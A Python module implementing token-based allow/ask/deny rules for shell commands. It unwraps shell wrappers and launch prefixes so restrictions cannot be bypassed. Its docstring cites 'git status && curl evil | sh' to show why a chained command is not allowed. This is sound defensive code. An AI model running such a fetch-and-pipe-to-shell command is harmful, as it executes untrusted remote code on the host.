"""Owner allow/ask/deny rules for shell commands (``SHELL_CONFIG.command_rules``).

A rule pattern is an exact command (``git status``) or a command prefix ending
in ``:*`` (``npm run test:*``). Matching is token based, so ``npm run:*`` never
matches ``npm runx``, and the program token is compared by name
(``/usr/bin/git`` and ``git.exe`` both match ``git``).

Evaluation is asymmetric on purpose:

- ``deny`` and ``ask`` see every simple command, including commands unwrapped
  from ``bash -c`` style wrappers and with ``exec``/``nohup``/``sudo`` launch
  prefixes stripped, so a restriction cannot be sidestepped by wrapping.
- ``allow`` applies only when every literal simple command matches an allow
  rule, so ``git status && curl evil | sh`` is not allowed by ``git status``.

Precedence is deny > ask > allow; no match means the rules have no opinion.
"""

from __future__ import annotations

from collections.abc import Iterable
from dataclasses import dataclass

from kait_os_main.services.system.config_provider import ShellCommandRule

from .shell_command_parsing import normalize_command_name, tokenize_command
from .shell_validation import shell_simple_command_tokens

_PREFIX_SUFFIX = ":*"


@dataclass(frozen=True)
class ShellCommandRuleVerdict:
    effect: str | None = None
    pattern: str | None = None
    matched_command: str | None = None

    @property
    def reason(self) -> str:
        return f"shell_config.command_rules.{self.effect}: {self.pattern}"


@dataclass(frozen=True)
class _CompiledRule:
    rule: ShellCommandRule
    tokens: tuple[str, ...]
    prefix: bool

    def matches(self, command_tokens: tuple[str, ...]) -> bool:
        if len(command_tokens) < len(self.tokens):
            return False
        if not self.prefix and len(command_tokens) != len(self.tokens):
            return False
        if normalize_command_name(command_tokens[0]) != normalize_command_name(self.tokens[0]):
            return False
        return command_tokens[1 : len(self.tokens)] == self.tokens[1:]


def _compile(rule: ShellCommandRule) -> _CompiledRule | None:
    prefix = rule.pattern.endswith(_PREFIX_SUFFIX)
    body = rule.pattern[: -len(_PREFIX_SUFFIX)] if prefix else rule.pattern
    tokens = tuple(tokenize_command(body))
    return _CompiledRule(rule=rule, tokens=tokens, prefix=prefix) if tokens else None


def _first_match(
    commands: Iterable[tuple[str, ...]],
    rules: Iterable[_CompiledRule],
) -> tuple[_CompiledRule, tuple[str, ...]] | None:
    rule_list = tuple(rules)
    for command_tokens in commands:
        for compiled in rule_list:
            if compiled.matches(command_tokens):
                return compiled, command_tokens
    return None


def evaluate_shell_command_rules(
    command: str | None,
    rules: Iterable[ShellCommandRule],
) -> ShellCommandRuleVerdict:
    compiled = [item for item in (_compile(rule) for rule in rules) if item is not None]
    text = str(command or "").strip()
    if not compiled or not text:
        return ShellCommandRuleVerdict()

    restrictive_commands = tuple(
        dict.fromkeys(
            (
                *shell_simple_command_tokens(text, include_wrapped=True, strip_launch_prefixes=True),
                *shell_simple_command_tokens(text, include_wrapped=True, strip_launch_prefixes=False),
            )
        )
    )
    for effect in ("deny", "ask"):
        hit = _first_match(restrictive_commands, (item for item in compiled if item.rule.effect == effect))
        if hit is not None:
            matched_rule, command_tokens = hit
            return ShellCommandRuleVerdict(
                effect=effect,
                pattern=matched_rule.rule.pattern,
                matched_command=" ".join(command_tokens),
            )

    allow_rules = [item for item in compiled if item.rule.effect == "allow"]
    literal_commands = shell_simple_command_tokens(text, include_wrapped=False, strip_launch_prefixes=False)
    if not allow_rules or not literal_commands:
        return ShellCommandRuleVerdict()
    first_hit: tuple[_CompiledRule, tuple[str, ...]] | None = None
    for command_tokens in literal_commands:
        hit = _first_match((command_tokens,), allow_rules)
        if hit is None:
            return ShellCommandRuleVerdict()
        first_hit = first_hit or hit
    assert first_hit is not None
    return ShellCommandRuleVerdict(
        effect="allow",
        pattern=first_hit[0].rule.pattern,
        matched_command=text,
    )


__all__ = ["ShellCommandRuleVerdict", "evaluate_shell_command_rules"]
